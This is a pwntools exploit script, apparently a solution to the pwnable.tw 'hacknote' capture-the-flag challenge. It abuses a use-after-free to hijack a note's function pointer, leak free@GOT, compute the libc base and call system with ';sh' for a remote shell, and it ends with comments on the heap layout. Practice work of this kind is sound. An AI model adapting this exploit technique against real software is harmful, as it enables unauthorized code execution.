from pwn import *

elf = ELF('./hacknote_patched')
context.terminal = ['tmux', 'splitw', '-h']
context.gdb_binary = "pwndbg"

libc = ELF("./libc.so.6")
#io = gdb.debug('./hacknote_patched', gdbscript='''''')
io = remote("chall.pwnable.tw", 10102)
def option(io, o):
    io.sendlineafter(b'Your choice :', str(o).encode())

def add_note(size, content):
    global io
    option(io, 1)
    io.sendlineafter(b'Note size :', str(size).encode())
    io.recvuntil(b'Content :')
    io.send(content)

def delete_note(index):
    global io
    option(io, 2)
    io.sendlineafter(b'Index :', str(index).encode())

def print_note(idx):
    global io
    option(io, 3)
    io.sendlineafter(b'Index :', str(idx).encode())
add_note(0x8, b"A"*0x8)
add_note(0x16, b"B"*0x16)
delete_note(0)
delete_note(1)
    

log.info("free@got addr: " + str(hex(elf.got['free'])))
add_note(0x8, p32(0x0804862B) + p32(elf.got['free'])) # note func

print_note(0)
leak = u32(io.recv(4))
log.success("LEAKED free@got: " + str(hex(leak)))

libc_base = leak - libc.symbols["free"]
log.success("LEAKED libc base: " + str(hex(libc_base)))

system = libc_base + libc.symbols["system"]
binsh = libc_base + next(libc.search(b"/bin/sh\x00"))
log.success("system: " + hex(system))
log.success("/bin/sh: " + hex(binsh))

delete_note(2)

input("break at 0x0804872C")

add_note(0x8, p32(system) + b';sh\x00')   

print_note(0)
io.interactive()









#malloc 8 malloc 8 
#malloc 8 malloc 16

#free 1
#free 2
# tcache(0x8):
# 8 - note_struct 2
# 8 - note_struct 1
# 8 - str 1

# create a, size = 8
# a note_struct takes note_struct 2s place
# a string takes note_struct 1
# overwrite note_struct 1 with note_func and whatever i wanna leak, free@got 